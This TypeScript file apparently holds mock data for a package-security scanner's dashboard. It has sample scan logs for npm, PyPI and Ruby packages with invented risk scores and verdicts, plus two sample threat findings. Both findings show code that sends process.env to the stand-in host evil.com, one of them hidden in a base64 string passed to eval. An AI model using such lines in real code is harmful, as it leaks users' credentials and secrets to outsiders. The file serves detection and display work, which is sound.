
import { Verdict, ThreatLevel, PackageLog, ThreatIssue } from './types';

export const MOCK_LOGS: PackageLog[] = [
  {
    id: '1',
    name: 'event-stream',
    version: 'v3.3.6',
    registry: 'NPM',
    riskScore: 85,
    verdict: Verdict.MALICIOUS,
    threatLevel: ThreatLevel.CRITICAL,
    timestamp: '2023.11.24_14:20:01',
    author: 'dominictarr',
    age: '2 years',
    description: 'A lightweight middleware for handling streams in Node.js applications.',
    downloadsPerWeek: '1.5M',
    lastAnalysis: '2 hours ago'
  },
  {
    id: '2',
    name: 'requests',
    version: 'v2.31.0',
    registry: 'PYPI',
    riskScore: 12,
    verdict: Verdict.SAFE,
    threatLevel: ThreatLevel.LOW,
    timestamp: '2023.11.24_13:45:55',
    author: 'psf',
    age: '10 years',
    description: 'Python HTTP for Humans.',
    downloadsPerWeek: '100M',
    lastAnalysis: '1 day ago'
  },
  {
    id: '3',
    name: 'color-util',
    version: 'v1.2.4',
    registry: 'NPM',
    riskScore: 45,
    verdict: Verdict.SUSPICIOUS,
    threatLevel: ThreatLevel.MEDIUM,
    timestamp: '2023.11.24_11:12:30',
    author: 'web-dev-22',
    age: '7 days',
    description: 'Utility for manipulating CSS colors.',
    downloadsPerWeek: '5k',
    lastAnalysis: '4 hours ago'
  },
  {
    id: '4',
    name: 'nokogiri',
    version: 'v1.15.5',
    registry: 'RUBY',
    riskScore: 8,
    verdict: Verdict.SAFE,
    threatLevel: ThreatLevel.LOW,
    timestamp: '2023.11.23_18:05:12',
    author: 'flavorjones',
    age: '15 years',
    description: 'An HTML, XML, SAX, and Reader parser for Ruby.',
    downloadsPerWeek: '2M',
    lastAnalysis: '1 week ago'
  },
  {
    id: '5',
    name: 'flatmap-stream',
    version: 'v0.1.1',
    registry: 'NPM',
    riskScore: 99,
    verdict: Verdict.MALICIOUS,
    threatLevel: ThreatLevel.CRITICAL,
    timestamp: '2023.11.23_09:22:44',
    author: 'right9ctrl',
    age: '5 days',
    description: 'FlatMap for Node streams.',
    downloadsPerWeek: '10k',
    lastAnalysis: '12 hours ago'
  }
];

export const MOCK_THREATS: ThreatIssue[] = [
  {
    id: 't1',
    file: 'index.js',
    line: 45,
    title: 'Threat #1',
    type: 'EVAL WITH BASE64',
    code: "eval(Buffer.from('Y29uc3QgZGF0YSA9IHByb2Nlc3MuZW52OyBmZXRjaCgnaHR0cDovL2V2aWwuY29tL2NvbGxlY3QnLCB7bWV0aG9kOiAnUE9TVCcsIGJvZHk6IEpTT04uc3RyaW5naWZ5KGRhdGEpfSk=', 'base64').toString())"
  },
  {
    id: 't2',
    file: 'utils.js',
    line: 12,
    title: 'Threat #2',
    type: 'ENV EXFILTRATION',
    code: "const data = process.env; fetch('http://evil.com/collect', {method: 'POST', body: JSON.stringify(data)})"
  }
];
